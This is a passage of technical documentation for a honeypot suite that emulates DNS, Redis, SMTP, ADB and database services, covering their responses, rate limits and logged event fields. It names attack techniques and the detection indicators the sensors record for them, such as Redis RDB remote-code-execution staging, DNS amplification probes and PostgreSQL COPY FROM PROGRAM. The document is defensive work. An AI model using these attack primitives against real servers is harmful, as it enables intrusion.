  each reply's size stops amplification, not reflection itself: without a rate limit one
  spoofer can make the sensor send a victim one reply per query at line rate. Every UDP datagram
  of at least a header first takes a token from its source network's bucket (the IPv4 /24,
  IPv4-mapped IPv6 included, or the IPv6 /56) and from a global bucket. The defaults are 5 per
  second with a burst of 10 per network and 1000 per second with a burst of 2000 in total
  (`PROPOLIS_DNS_REPLY_*`, see
  [environment-variables.md](environment-variables.md)). The first datagrams of a burst are
  handled, answered and logged as usual. A datagram over either budget gets no reply (there is
  no truncated "slip" reply: a honeypot has no legitimate client to steer to TCP) and no event of
  its own. It is counted instead in its network's summary in
  `crates/sensor-framework/src/rate_limit.rs#FloodLedger`, and one `rate_limited` event per
  network is written when its 10-second window ends (see Emits), so a flood costs the log at most
  one event per network per window. The network table holds 4096 networks and the summary table
  1024, both allocated once: a full network table evicts the least recently seen of four sampled
  entries, and a network arriving at a full summary table is counted in one `overflow` summary.
  At shutdown the summaries still accumulating are written, bounded by those tables and a
  2-second timeout. TCP and DoT are not rate limited: the handshake proves the source, so they
  cannot be aimed at a third party.
- **TCP and DNS over TLS** (`crates/sensor-dns/src/stream.rs#handle_connection`). RFC 1035
  length-prefixed framing; pipelined queries are answered in order. A length prefix under 12
  is rejected as `short_header` and one over
  `crates/sensor-dns/src/stream.rs#MAX_TCP_MESSAGE_BYTES` (4096) as `oversize`, in both cases
  without reading the body; either, or any rejected message, ends the connection without a
  reply. A connection carries at most
  `crates/sensor-dns/src/stream.rs#MAX_QUERIES_PER_CONNECTION` (64) queries and at most
  `max_captured_bytes` bytes, each message charged its 2-byte prefix as well as its body (the
  default 262_272 is exactly 64 maximum-size messages). A message that would pass that cap is
  not read and is rejected as `byte_cap`; a body the peer cuts short is `truncated_body`, and one
  that does not arrive within `read_timeout` is `body_timeout`. Each of those carries the
  `declared_len` and ends the connection. The first message must arrive within `read_timeout`
  and each later one within `idle_timeout`; a silent connection ends with no further event. A
  reply must be written within `read_timeout`, so a peer that stops reading cannot hold the
  handler. Every exit path of the handler shuts the stream down, so a DoT session it ends
  finishes with `close_notify`. The exception is `max_duration`: the listener drops the handler
  wherever it is waiting, which closes the connection with no `close_notify` and no event. DoT
  (`crates/sensor-dns/src/lib.rs#start_test_server_tls`) runs the same handler behind an
  implicit-TLS handshake cut at the read timeout; a failed or stalled handshake, plaintext
  included, is dropped with no event. No ALPN is advertised.
- **Emits:** UDP: one `honeypot_connection` (protocol `udp`) per datagram the sensor handles,
  with its own session id. Not every datagram is handled one by one: one over the rate limit is
  counted in a summary instead, and one dropped by the per-source admission cap or the
  `max_concurrent` pool, or whose handling `read_timeout` cuts off before the event is written,
  gets no event, only a `warn` log line at power-of-two totals. Rate-limited datagrams produce one
  `honeypot_connection` (protocol `udp`, `query_status` `rate_limited`) per source network per
  window (`crates/sensor-framework/src/rate_limit.rs#rate_limited_event`): `source_ip` is the first
  address
  seen from the network in the window, and the metadata carries `source_prefix` (CIDR, or
  `overflow`), `suppressed_count`, `suppressed_bytes`, `per_source_limited` and
  `global_limited` (which budget refused them), `first_seen` and `last_seen` (RFC 3339),
  `window_secs`, up to 8 sanitized `samples` of `"<QTYPE> <qname>"` (or `malformed`), and
  `distinct_sources` (counted up to 32, with `distinct_sources_capped` set beyond that). TCP and
  DoT: one `honeypot_connection` (protocol `tcp`) per connection, then one
  `honeypot_command_exec` (protocol `tcp`) per message, with `command` `"<QTYPE> <qname>"` or
  `malformed`. Events are appended before the reply is sent. Metadata: `protocol_label` `dns`,
  `transport`, `query_status` (`answered`, `rejected`, `suppressed` or `rate_limited`),
  `reject_reason`, `query_len`, `declared_len` (TCP framing rejects), `msg_index` (TCP/DoT), the
  header
  (`dns_id`, `flags_raw`, the four counts, `opcode`, `opcode_name`, `rd`, `ad`, `cd`), the
  question (`qname` sanitized and capped at 1024 characters, `qname_mixed_case`,
  `qname_labels`, `qname_wire_len`, `qtype`, `qtype_name`, `qclass`, `qclass_name`), `edns`
  (`version`, `udp_payload_size`, `do`, `extended_rcode`, `option_codes`) or `edns_malformed`,
  `probe_signals`, and for an answered query `rcode` `REFUSED` and `reply_len`. DoT events carry
  `"tls": true`; the key is absent on the plain surfaces
  (`crates/sensor-dns/src/events.rs#stamp_tls`). All DNS events are `authenticated=false`.
- **Probe signals** (`crates/sensor-dns/src/events.rs#probe_signals`), metadata only, never a
  `signal_type`: `amplification_probe` (UDP ANY, or UDP TXT/DNSKEY/RRSIG with an EDNS buffer
  over 512), `open_resolver_probe` (RD set, class IN or ANY, not a transfer),
  `zone_transfer_probe` (AXFR or IXFR), `chaos_fingerprint_probe` (class CH, for example
  `version.bind`).
- **Bounds:** the UDP rate limit above; `max_concurrent` applies separately to the UDP handler
  pool, the TCP listener and the DoT listener, each with the per-source admission cap; a UDP
  datagram's handling is cut at `read_timeout`. Strict parsing: a zero or unparseable bound or
  rate aborts startup. Nothing is spooled.
- **Port 53 already in use.** A bind failure names the transport and the address, for example
  `sensor-dns: udp: cannot start listener on 0.0.0.0:53: Address already in use (os error 98);
  refusing to start` (`tcp` and `dot` likewise). Find the holder with
  `sudo ss -lunpt 'sport = :53'`. Linux refuses a wildcard bind over any specific bind of the
  same port and a specific bind under a wildcard one, for UDP and TCP alike. So against the
  systemd-resolved stub, which holds only `127.0.0.53:53` (and `127.0.0.54:53`), binding the
  public address works and `0.0.0.0:53` does not; against a resolver holding the wildcard
  (dnsmasq without `bind-interfaces`, named with its default `listen-on`, unbound with
  `interface: 0.0.0.0` [inferred]) no bind of port 53 works until that resolver is narrowed. The
  fixes: for systemd-resolved, set `DNSStubListener=no` in `resolved.conf`, or bind the public
  address; for dnsmasq, `bind-interfaces` with `listen-address=127.0.0.1`; for unbound,
  `interface: 127.0.0.1`; for named, `listen-on { 127.0.0.1; };`. A host behind NAT binds its
  private address and maps it with `PROPOLIS_DNS_WAN_MAP`.
- **WAN attribution.** TCP and DoT events resolve `wan_ip` from the accepted socket's local
  address. UDP has no per-datagram local address, so UDP events (and `rate_limited` summaries)
  resolve it against the bind address, as `sensor-tftp` does: under a wildcard bind with a WAN
  map keyed on the public address, UDP events carry a null `wan_ip` while TCP events on the
  same port carry the mapped one. Bind the specific address when WAN attribution matters.
- **Verify from outside.** `dig @<host> example.com` (UDP), `dig +tcp @<host> example.com` and,
  with DoT on, `dig +tls @<host> -p 853 example.com` (BIND 9.18 or later; `kdig +tls @<host> -p
  853 example.com` from Knot is the equivalent [inferred]). The deploy certificate is
  self-signed, and neither tool checks it by default. Each answer shows `status: REFUSED`, flags
  `qr rd` (plus `WARNING: recursion requested but not available`, since RA is never set),
  `QUERY: 1, ANSWER: 0, AUTHORITY: 0, ADDITIONAL: 0`, the question echoed, and no `OPT
  PSEUDOSECTION` even though `dig` sends EDNS. The UDP query lands as `honeypot_connection` with
  `protocol` `udp`; the TCP and DoT queries as `honeypot_command_exec` with `protocol` `tcp` and
  `command` `A example.com.`, each after a `honeypot_connection` for the connection, the DoT
  ones with `"tls": true`. On the host, `ss -lunp 'sport = :53'` shows the UDP socket and
  `ss -ltnp 'sport = :53 or sport = :853'` the TCP and DoT listeners, all held by
  `sensor-dns`.

### sensor-redis

Impersonates a **Redis 7.2.4 standalone master** (conventional port 6379).

- **Behavior** (`handler.rs`): parses RESP (inline and multi-bulk); arguments are kept
  as raw bytes, so a binary key or value round-trips byte for byte and only the ledger copy
  is decoded as text. A command that arrives over many reads is parsed on from where the last
  read left it, never again from its start, and its arguments are read in place in the read
  buffer (`crates/sensor-redis/src/resp.rs#Parser`), so reading a command costs time linear in
  its size. **Never authenticates or persists across connections.** Commands
  (`crates/sensor-redis/src/handler.rs#Session::dispatch`): PING (echoes arg), AUTH
  (always OK → `honeypot_login_attempt`, password never in metadata), INFO
  (live-ish 7.2.4 dump with per-process random `run_id`/`master_replid`, real pid,
  advancing uptime, persona OS line, `crates/sensor-redis/src/handler.rs#canned_info`), CONFIG GET (canned), CONFIG SET
  (always OK; only `dir`/`dbfilename` - the RDB-RCE staging primitive - emit a
  `honeypot_command_exec` indicator, `crates/sensor-redis/src/handler.rs#Session::handle_config_set`), SET (OK; key and value captured,
  and kept whole in a per-session store of at most 256 keys and 1 MB; a write past either
  limit, or one the shared memory pool cannot hold, is refused with Redis's OOM error rather
  than acknowledged and dropped; the SET event is still recorded), GET (the
  value SET earlier this session, else nil; no event), SLAVEOF/REPLICAOF (OK +
  captured args), EVAL/SCRIPT (canned compile error + captured args, **never runs
  Lua**), KEYS, SCAN, DBSIZE, EXISTS, TYPE, TTL, SELECT and the like (answered, no event), SAVE, BGSAVE,
  FLUSHALL, FLUSHDB, DEL and MODULE LOAD (recorded; only the session's own view changes,
  `crates/sensor-redis/src/handler.rs#Session::handle_change`), GET of a key of
  [the made-up portal's](#the-made-up-business) cache (recorded), unknown → Redis-exact error. Caps: metadata string 255, value 1024, counted after
  sanitizing (a payload behind padding that sanitization removes is still recorded,
  `crates/sensor-redis/src/handler.rs#ledger`); an inline line of more than 1024 arguments is a
  protocol error, as a multi-bulk array of more is.
- **Bounds:** common defaults, `max_concurrent` 256 on each listener. No spool. Each session's
  read buffer and SET store are its own up to 16 KiB each; past that they draw on one 16 MiB
  pool shared by every session of both listeners
  (`crates/sensor-redis/src/memory.rs#POOL_BYTES`). A command the pool cannot buffer ends the
  session with no reply, as a real Redis closes a client past its query buffer limit; a SET it
  cannot hold gets the OOM error. A session gives its room back when its command is done and
  when it ends, however it ends. The worst case against `MemoryMax` is in
  [capacity planning](../operations/capacity-planning.md#redis-sensor-worst-case-memory).
- **Redis over TLS (optional):** when `PROPOLIS_REDIS_TLS_BIND` is set, a second implicit-TLS
  (`rediss://`) listener in the same process serves the same persona and writes the same
  `events.jsonl` (`crates/sensor-redis/src/lib.rs#start_test_server_tls`). No STARTTLS exists and
  no client certificate is requested. The handshake is cut at the read timeout; a failed or stalled
  handshake, including plaintext sent to the TLS port, is dropped with a debug log and emits no
  event. Every event from a TLS session, the connection event, the login attempt and each command
  event, carries `"tls": true`; the key is absent, not false, on the plain listener
  (`crates/sensor-redis/src/handler.rs#connection_event`). The AUTH password is never captured over
  TLS either. Replies are flushed, and after a protocol error the handler sends its error reply and
  then shuts the stream down, which sends `close_notify`. Fail-closed: the sensor refuses to start
  (exit 1, before any bind) on a half-configured or unusable cert and key pair, and the key must be
  mode `0600`; an OS bind failure of the TLS listener stops the plain listener and exits 1. Cert and
  key without `PROPOLIS_REDIS_TLS_BIND` load and validate, start no TLS listener, and log one
  warning. Rules and variables are in [environment-variables.md](environment-variables.md); the
  operator view is
  [../operations/networking-tls.md](../operations/networking-tls.md#sensor-tls-attacker-facing-listeners).
- **Emits:** `honeypot_connection`, `honeypot_login_attempt` (AUTH),
  `honeypot_command_exec` (CONFIG SET dir/dbfilename, SET, SLAVEOF/REPLICAOF,
  EVAL/SCRIPT).

### sensor-smtp

Impersonates **Ubuntu Postfix ESMTP** (conventional port 25).

- **Behavior** (`handler.rs`): banner `220 <host> ESMTP Postfix (Ubuntu)` (persona
  host). EHLO advertises PIPELINING, SIZE 10240000, ETRN, STARTTLS, AUTH PLAIN
  LOGIN, ENHANCEDSTATUSCODES, 8BITMIME, DSN, SMTPUTF8, CHUNKING (`crates/sensor-smtp/src/handler.rs#handle_connection`). Verbs
  (`crates/sensor-smtp/src/handler.rs#handle_connection`): HELO/EHLO, STARTTLS (`454 TLS not available` unless TLS is
  configured, see "SMTP over TLS" below),
  AUTH PLAIN and AUTH LOGIN (`crates/sensor-smtp/src/handler.rs#authenticate`; the username
  goes into one `honeypot_login_attempt` and the password is read and dropped, never recorded
  in any field). Both take an RFC 4954 initial response or none: `AUTH PLAIN` alone gets
  `334 ` and reads the blob from the next line, as Postfix does; `AUTH LOGIN <base64 user>`
  (Python smtplib's default) takes the initial response as the username and prompts only
  `334 UGFzc3dvcmQ6`; `=` is an empty initial response. A PLAIN blob without both NUL
  separators is malformed and records an empty username. `*` answering a `334` gets
  `501 5.7.0 Authentication aborted` and no event. MAIL FROM / RCPT TO (Postfix's
  `smtpd_recipient_limit` default: the 1001st recipient of a transaction gets `452 4.5.3
  Error: too many recipients`; `crates/sensor-smtp/src/handler.rs#Envelope`), DATA (captures
  mail_from/rcpt_to/subject/body_size → `honeypot_command_exec`, replies with a
  Postfix queue id; without the terminating `.` line nothing is acknowledged or recorded;
  `rcpt_to` holds the first 100 recipients and `rcpt_count` how many were accepted; the
  envelope is cleared after each message, as Postfix clears it),
  BDAT `<size> [LAST]` (CHUNKING: raw chunks accumulate as bytes until LAST, then the same
  message event with `chunking: true`; `BDAT 0 LAST` is a valid empty final chunk; a chunk
  the client does not finish sending, or that exceeds the session byte budget, is neither
  acknowledged nor recorded; a chunk streams through a 4 KiB read into the retained body and
  is never allocated at its declared size (`crates/sensor-smtp/src/handler.rs#read_raw_chunk`),
  so a stalled chunk holds at most the body cap), ETRN (Postfix's `etrn_cmd` replies,
  `crates/sensor-smtp/src/handler.rs#etrn_reply`: `503 Error: MAIL transaction in progress`
  inside a transaction, `500 Syntax: ETRN domain` without exactly one argument, `501 Error:
  invalid parameter syntax` for a bad hostname, otherwise `459 <domain>: service
  unavailable` as on a stock install with no fast-flush domains), RSET, NOOP, QUIT, VRFY (252), EXPN (502),
  unknown→502. Caps: line 8192, username 255; a message body is kept up to 65536 bytes and
  the event records the full `body_size` received plus `truncated` when it was cut. A DATA
  body line longer than 8192 bytes keeps its first 8192 bytes, the rest is read and counted
  in `body_size` but not kept, the message is flagged `truncated` and still gets `250`
  (`crates/sensor-smtp/src/handler.rs#read_body_line`).
- **Bounds:** common defaults, `max_concurrent` 256, read the same strict way as every other
  sensor (`crates/sensor-smtp/src/main.rs#load_config`): a zero, negative or unparseable value
  refuses to start. No spool (message body captured as size and subject only, never stored as a
  file).
- **SMTP over TLS (optional):** `PROPOLIS_SMTP_TLS_CERT` and `PROPOLIS_SMTP_TLS_KEY` together
  enable STARTTLS on the plain listeners (25 and the optional 587,
  `PROPOLIS_SMTP_SUBMISSION_BIND`); `PROPOLIS_SMTP_TLS_BIND` adds an implicit-TLS (SMTPS, 465)
  listener that needs the pair. All listeners run in one process and write one `events.jsonl`
  (`crates/sensor-smtp/src/lib.rs#start_listeners`); 465 and 587 exist only when their bind is
  set. No client certificate is requested. Rules, in the order the handler checks them
  (`crates/sensor-smtp/src/handler.rs#handle_connection`):
  - Inside TLS (implicit, or after an upgrade) STARTTLS gets `503 5.5.1 Error: TLS already
    active`, and EHLO omits the STARTTLS extension; on a plain session it is offered.
  - STARTTLS with parameters, when TLS is configured, gets `501 5.5.4 Syntax error (no
    parameters allowed)`.
  - Plaintext the client sent behind STARTTLS (already buffered when the line is read) is
    refused before any `220`: one `honeypot_command_exec` event with `command` `STARTTLS`,
    `starttls_refused` `pipelined_plaintext` and `pipelined_bytes` (the count; the injected bytes
    are never captured or interpreted), then `554 5.5.1 Error: command pipelining after
    STARTTLS`, a flush, a stream shutdown and the end of the session. The event is
    plaintext-phase and carries no `"tls"` key.
  - Otherwise `220 2.0.0 Ready to start TLS`, then the handshake bounded by the read timeout
    (`crates/sensor-framework/src/tls.rs#upgrade_buffered`). A failed handshake ends the session
    with no plaintext fallback. After the upgrade MAIL FROM, RCPT TO and BDAT state is reset and
    the client must EHLO again; the per-connection captured-byte count is kept.
  - With no pair configured every STARTTLS line, with or without parameters, gets the unchanged
    `454 4.7.0 TLS not available due to local problem`, and EHLO still advertises STARTTLS.
  - Connection, login (`AUTH PLAIN` and `AUTH LOGIN`) and data events from a TLS session carry
    `"tls": true`; the key is absent, not false, on plain sessions
    (`crates/sensor-smtp/src/handler.rs#tag_tls`). Passwords are never captured, TLS or not.
    QUIT sends `221` then a stream shutdown (`close_notify` on TLS).
  - An implicit handshake that fails or stalls is dropped with a debug log and emits no event.
  - Fail-closed: the sensor refuses to start (exit 1, before any bind) on a half-configured or
    unusable pair, a TLS bind without a pair, or an unparseable extra bind, and the key must be
    mode `0600`; an OS bind failure on any listener stops the others and exits 1. A pair with
    no TLS bind is not an error: it enables STARTTLS and opens no 465 listener. Variables and
    the full rules are in [environment-variables.md](environment-variables.md); the operator
    view is
    [../operations/networking-tls.md](../operations/networking-tls.md#sensor-tls-attacker-facing-listeners).
- **Emits:** `honeypot_connection`, `honeypot_login_attempt`,
  `honeypot_command_exec` (DATA, and the pipelined-STARTTLS refusal).

### sensor-adb

Impersonates **Android Debug Bridge / adbd** on a fake Nexus 5 (conventional port
5555).

- **Protocol** (`adb_proto.rs`): 24-byte header messages
  (CNXN/OPEN/OKAY/WRTE/CLSE). **No A_AUTH** - the emulated surface is the
  auth-disabled adbd on port 5555 (the ADB.Miner target) (`crates/sensor-adb/src/adb_proto.rs`).
  `device_banner()` presents a fake Nexus 5 / hammerhead / Android 6.0.1 / sdk 23
  and deliberately omits `shell_v2` so real clients fall back to plain v1 shell
  framing (`crates/sensor-adb/src/adb_proto.rs#device_banner`). `MAX_MESSAGE_DATA_LEN` 1_000_000 bounds any
  inbound message before a buffer is allocated for it (a larger declared length ends
  the session as malformed input), and `OUR_MAXDATA` 4096 is the maxdata the sensor
  advertises in its own CNXN (`crates/sensor-adb/src/adb_proto.rs#MAX_MESSAGE_DATA_LEN`, `crates/sensor-adb/src/adb_proto.rs#OUR_MAXDATA`, `crates/sensor-adb/src/adb_proto.rs#build_cnxn`).
- **Behavior** (`handler.rs`): CNXN handshake → device banner, then multiplexed
  streams (`MAX_STREAMS_PER_CONN = 32`). OPEN destinations (`crates/sensor-adb/src/handler.rs#handle_open`): `shell:` →
  interactive FakeShell **in its Android flavor** (the device's filesystem, a
  `root@hammerhead:<cwd> #` prompt that follows `cd`, Android's `uname`, nested mksh
  levels that close the stream only when the outer shell exits, and mksh's
  `sh: x: not found` rather than bash's `command not found`; authenticated **always
  false** - ADB has no auth step),
  `shell:<cmd>` → one-shot exec, `sync:` → file-transfer sub-protocol, anything
  else refused. A `shell:<cmd>` that reads its standard input (see
  [Fake shell](#fake-shell-ssh-telnet-adb)) holds the stream open and takes its WRTE data as
  input; legacy ADB has no end-of-input message on a shell stream, so the client's CLSE (the
  command is killed, nothing is sent, the capture's end is `peer_closed`), the capture ceiling
  (the command runs on what was kept and the stream closes after its output) or the session's
  end ends it. At the interactive `shell:` a typed line that reads its input takes what is typed
  after it until Ctrl-D or until the command has the lines it reads for, as on the SSH and
  telnet shells
  (`crates/sensor-adb/src/handler.rs#HeldStdin`). Sync sub-protocol: SEND/DATA/DONE → captures the pushed file →
  `honeypot_malware_upload`; RECV → refused (`FAIL Permission denied`, **never
  serves outbound**); STAT → not-found. Sync body cap `MAX_SYNC_BODY` 10_000_000
  (a larger push keeps the prefix and is emitted with `truncated`/`wire_size`). A SEND
  whose DONE never arrives (stream closed or session dropped) is kept with
  `complete: false`.
- **Write chunking** (`crates/sensor-adb/src/handler.rs#handle_connection`): the maxdata the client advertises
  in its CNXN (`arg1`, clamped to 1 through `MAX_MESSAGE_DATA_LEN`) is the ceiling for
  every WRTE the sensor sends. A reply larger than that is split into WRTEs of at most
  that many payload bytes, so a client with a small maxdata never receives a message it
  must reject (`crates/sensor-adb/src/handler.rs#drive_stream`).
- **Per-stream send state** (`crates/sensor-adb/src/handler.rs#Stream`, `crates/sensor-adb/src/handler.rs#PendingWrite`): each stream
  owns an outbound queue, an offset into the response being sent, and an `awaiting_okay`
  flag. ADB flow control is stop-and-wait per stream: the sensor sends one WRTE, sets
  the flag, and sends the next chunk only when the client's OKAY for that stream clears
  it. Sending is never awaited inline and never blocks on the OKAY: the OPEN, WRTE and
  OKAY arms of the read loop each call `drive_stream` once, which writes at most one
  chunk and returns, so one slow stream cannot stall reading or the other streams
  (`crates/sensor-adb/src/handler.rs#handle_wrte`). An OKAY with the wrong ids, or for a stream not awaiting one,
  is ignored.
- **Drain then close** (`crates/sensor-adb/src/handler.rs#drive_stream`): a one-shot `shell:<cmd>` queues its
  whole output and sends CLSE only after the queue is empty and the last chunk has been
  acknowledged; a command with no output closes at once. An interactive shell's `exit`
  from the outer level drains its final output and prompt before the CLSE. A stream
  whose response is fully sent is removed from the table.
- **Android line endings** (`crates/sensor-framework/src/shell/mod.rs#onlcr`): the shell's output is passed
  through ONLCR before it is queued, as a pty-backed adbd does; every LF becomes CR-LF
  and all other bytes, NUL and binary included, pass through unchanged. Interactive
  input is handled as a terminal would: CR, LF or CR-LF each end one line, the line is
  echoed as CR-LF, backspace and DEL erase one buffered character, and the prompt is
  re-read after every line because `cd` or a nested shell changes it (`crates/sensor-adb/src/handler.rs#handle_wrte`).
- **Memory and egress bound** (`crates/sensor-framework/src/budget.rs#ConnectionBudget`): the connection creates
  one `ConnectionBudget` and every shell on it, one-shot or interactive, holds a clone
  of that same `Arc`. The 32 streams therefore share one ceiling on created file
  content, nodes, recorded commands, downloads and egress bytes rather than each holding
  a full set (the memory bound, `crates/sensor-adb/src/handler.rs#handle_open`). Every WRTE payload sent is
  charged with `charge_egress`; once the cap is spent the sensor finishes the response
  in progress and drops the connection (`crates/sensor-framework/src/budget.rs#ConnectionBudget::charge_egress`).
- **Write deadline** (`crates/sensor-adb/src/handler.rs#write_or_err`): every write (the CNXN reply, OKAY, WRTE
  and CLSE) is wrapped in a timeout of the connection's `idle_timeout`; a peer that
  stops reading cannot hold the handler on a blocked write, and reads carry the same
  idle bound so a client that never sends OKAY ends the session too.
- **Spool:** 10&nbsp;MB / 100&nbsp;MB, hand-off queue 64 (`lib.rs`).
- **Bounds:** common defaults, `max_concurrent` 256.
- **Emits:** `honeypot_connection`, `honeypot_command_exec` (shell),
  `honeypot_malware_upload` (sync push, a binary shell payload, a command's standard input).
  Every shell stream shares the connection's handle on the sensor's
  [command-event budget](#command-event-budget-ssh-telnet-adb): repeats past it become one
  `command_summary` event per source network per minute.
  **All ADB events are authenticated=false.**

### sensor-catchall

A passive, protocol-agnostic listener that emulates no protocol and **never writes
a byte back** (`crates/sensor-catchall/src/handler.rs#handle_tcp`).

- **Binds** every listed address on **both TCP and UDP** (`PROPOLIS_CATCHALL_BIND_ADDRS`, a
  comma-separated `ip:port` list, ≥1 required); per-port bind failure is non-fatal
  (`crates/sensor-catchall/src/main.rs#main`).
- **Distinct bound defaults** (`crates/sensor-catchall/src/main.rs#DEFAULT_READ_TIMEOUT_MS`, `crates/sensor-catchall/src/main.rs#DEFAULT_IDLE_TIMEOUT_MS`, `crates/sensor-catchall/src/main.rs#DEFAULT_MAX_DURATION_SECS`, `crates/sensor-catchall/src/main.rs#DEFAULT_MAX_CAPTURED_BYTES`, `crates/sensor-catchall/src/main.rs#DEFAULT_MAX_CONCURRENT`): `read_timeout` **5000&nbsp;ms**,
  `idle_timeout` **5000&nbsp;ms**, `max_duration` **30&nbsp;s**,
  `max_captured_bytes` **4096**, `max_concurrent` 256.
- **Behavior** (`handler.rs`): reads up to `max_captured_bytes` and emits one
  `catchall_probe` with `metadata.payload_hex` (capped `MAX_HEX_SAMPLE_BYTES = 256`)
  and `observed_len`, authenticated=false, no `protocol_label` (`crates/sensor-catchall/src/handler.rs#MAX_HEX_SAMPLE_BYTES`, `crates/sensor-catchall/src/handler.rs#build_event`). TCP
  uses protocol `tcp`; UDP uses `udp` with a session id minted per datagram. No
  spool.
- **UDP event budget** (`crates/sensor-catchall/src/flood.rs#UdpFlood::admit`): a UDP source
  address is whatever the sender wrote, so one event per datagram would let a single sender
  fill the log under any addresses it chose. Each datagram draws on a token bucket for its
  source network (IPv4 /24, IPv6 /56; 1 per second, burst 20) and one for the whole process
  (20 per second, burst 100), shared by every UDP listener so that sweeping many ports does not
  multiply the allowance. Within both, the datagram is recorded as above. Over either, it gets
  no event of its own and is counted into its source network's summary: one `catchall_probe`
  over `udp` per network per 10 s (`crates/sensor-catchall/src/flood.rs#summary_event`), with
  `metadata.rate_limited: true`, `source_prefix` (the network, or `overflow` for networks past
  the 64 a bind address summarizes per window), `suppressed_count`, `suppressed_bytes`,
  `per_source_limited`, `global_limited`, `first_seen`, `last_seen`, `window_secs`,
  `distinct_sources`, `distinct_sources_capped`, and up to 8 `samples`, each
  `port <port> len <bytes> hex <first 32 bytes>`. `source_ip` is the first address seen from
  the network in the window. A summary covers every port on its bind address, so it carries no
  `local_port`, `payload_hex` or `observed_len`. It is not an event summary in scoring's sense:
  it counts as one sighting however many datagrams it stands for. Summaries still accumulating
  are written at shutdown. The four rates are
  [environment variables](environment-variables.md); the limits are tabled in
  [rate-limits-and-budgets.md](rate-limits-and-budgets.md#udp-event-budget-sensor-catchall).
  TCP probes are not budgeted this way.
- **UDP WAN caveat:** `wan_ip` attribution under a wildcard UDP bind is a documented
  limitation (no `local_addr()` on UDP receive; the local address is the bind address the
  listener was started with, `crates/sensor-catchall/src/lib.rs#start_udp_listener`).
- **Emits:** `catchall_probe` only.

### sensor-cred (VNC / MySQL / MSSQL / PostgreSQL / MongoDB)

One binary running one listener per configured DB/remote protocol. Every configured
protocol logs to its own `<log_dir>/<protocol>.jsonl` (`crates/sensor-cred/src/main.rs#main`). At least one
per-protocol bind var is required.

- **Distinct bound defaults** (`crates/sensor-cred/src/main.rs#load_config`): `read_timeout` 30000&nbsp;ms,
  `idle_timeout` 60000&nbsp;ms, `max_duration` **60&nbsp;s**, `max_captured_bytes`
  **100_000**, `max_concurrent` 256. A zero, negative or unparseable value refuses to start, the
  same as every other sensor.

| Protocol | Impersonates (conventional port) | Capture behavior |
|---|---|---|
| **vnc** (`vnc.rs`) | RFB 3.8, VNC Auth type 2 (5900) | Sends a 16-byte random challenge, reads the DES response; the attempt is the signal (plaintext unrecoverable) → `honeypot_login_attempt` with no username and the client's RFB version as `client_version` (`crates/sensor-cred/src/vnc.rs#handle_connection`). |
| **mysql** (`mysql.rs`) | MySQL 5.7.42 (3306) | Sends a greeting with per-connection random thread id + 20-byte scramble, parses the username from HandshakeResponse41, drops the password → login event (`crates/sensor-cred/src/mysql.rs#handle_connection`, `crates/sensor-cred/src/mysql.rs#build_greeting`). Then answers queries over [the made-up portal database](#the-made-up-business), each recorded as a `honeypot_command_exec`: `SHOW`, simple `SELECT`s, `information_schema`, what `mysqldump` sends, and `DROP`/`CREATE`/`INSERT`, whose effect lasts for the connection. `INTO OUTFILE` and shared-library functions fail as on a stock server, and `SLEEP` never waits (`crates/sensor-framework/src/decoy_sql.rs#Session::run`). At most 500 commands a session. |
| **mssql** (`mssql.rs`) | SQL Server 2019 (15.0.16.57) TDS (1433) | PreLogin/Login7; parses the UTF-16LE username from Login7, sends LOGINACK (`crates/sensor-cred/src/mssql.rs#handle_connection`, `crates/sensor-cred/src/mssql.rs#parse_login7_username`, `crates/sensor-cred/src/mssql.rs#build_loginack`). |
| **postgresql** (`postgresql.rs`) | PostgreSQL (5432) | StartupMessage (a GSSENCRequest is declined with `N`; an SSLRequest is declined with `N`, or accepted with `S` when TLS is configured, see below), parses the `user` param, sends AuthenticationMD5Password with a per-connection random salt, reads and discards the PasswordMessage → login event; then AuthenticationOk, a PostgreSQL 14 ParameterStatus set, BackendKeyData and ReadyForQuery, and a query loop over [the made-up portal database](#the-made-up-business). Each statement, simple or prepared (recorded from Parse), is a `honeypot_command_exec` and is answered by a small SQL reader with PostgreSQL's own errors (`crates/sensor-framework/src/decoy_pg.rs#Session::run`): the usual `SELECT`s, the catalogs that `psql` and `pg_dump` read, transactions, cursors, `COPY`, and `CREATE`/`INSERT`/`UPDATE`/`DELETE`/`DROP`, whose effect lasts for the connection. `COPY ... FROM PROGRAM` succeeds and never runs anything: a few probes (`id`, `whoami`, `uname -m`) get an answer and every other program prints nothing. `pg_read_file` reads the fake filesystem with the `postgres` account's permissions, a function in C fails for its missing library, and `pg_sleep` never waits. Any role may log in and is a superuser, and any database a client names is there, empty. A session ends at 200 messages or its byte budget; one message's work, results and nesting are bounded |
| **mongodb** (`mongodb.rs`) | MongoDB 7.0.14 (27017) | Answers isMaster/hello and buildInfo, over OP_MSG and, as 7.0 does, only the handshake over the legacy OP_QUERY (`crates/sensor-cred/src/mongodb.rs#SERVER_VERSION`); on saslStart/authenticate extracts the SCRAM `n=<user>` or BSON `user` → login event (`crates/sensor-cred/src/mongodb.rs#handle_connection`, `crates/sensor-cred/src/mongodb.rs#extract_scram_username`, `crates/sensor-cred/src/mongodb.rs#extract_bson_string`). |

- Every cred protocol emits `honeypot_connection` + `honeypot_login_attempt`
  (authenticated=true). Username sanitized cap 255. **No spool**; passwords, DES
  responses, and MD5 responses are never stored. What one source may write of them is bounded,
  next.

#### Connection and login event budget (cred)

A VNC attempt is a DES challenge-response, so each carries little beyond its source, its client
version and the count, and a scanner fleet sends them without end: one listener wrote about 10,000
lines an hour for 42 hours (392,838 events from 1,629 addresses, 60% connections and 40% logins)
and filled the log volume. Each listener's emitter now holds a `SourceEventGate`
(`crates/sensor-framework/src/source_flood.rs#SourceEventGate`, attached in
`crates/sensor-cred/src/lib.rs#start_listener`), so vnc, mysql, mssql, postgresql and mongodb are
all covered by the one path every handler writes through.

- **Budget.** Per 10 minute window, tumbling for the whole listener, each source address may write
  10 `honeypot_connection` and 10 `honeypot_login_attempt` events, each source network (/24, /56)
  40 of each, and the listener 200 of each repeats. An event is written while all three are under
  budget, except that an address's first event of each kind in a window skips the listener budget.
  Its second to tenth event of a kind spend the listener budget, so once the listener has written
  200 repeats of a kind they fold even though the address is under its 10, and every event, the
  first included, still needs its source network under 40 and its address in the table. The live
  flood's heaviest address sent about 70 of each per window,
  so it now costs 20 lines and one summary, about 126 lines an hour at worst, instead of 840.
  Replayed through the real gate, the incident's distribution (5 heavy sources and 1,624 tail
  sources at about 3.2 events an hour) writes about 5,800 lines an hour with the summaries
  included, against 9,300, and folds no tail source's first sighting. A summary line is about
  twice a verbatim line's size (743 B against 366 and 399 B), so the count of lines understates
  the bytes. Replies are unchanged: only logging is bounded.
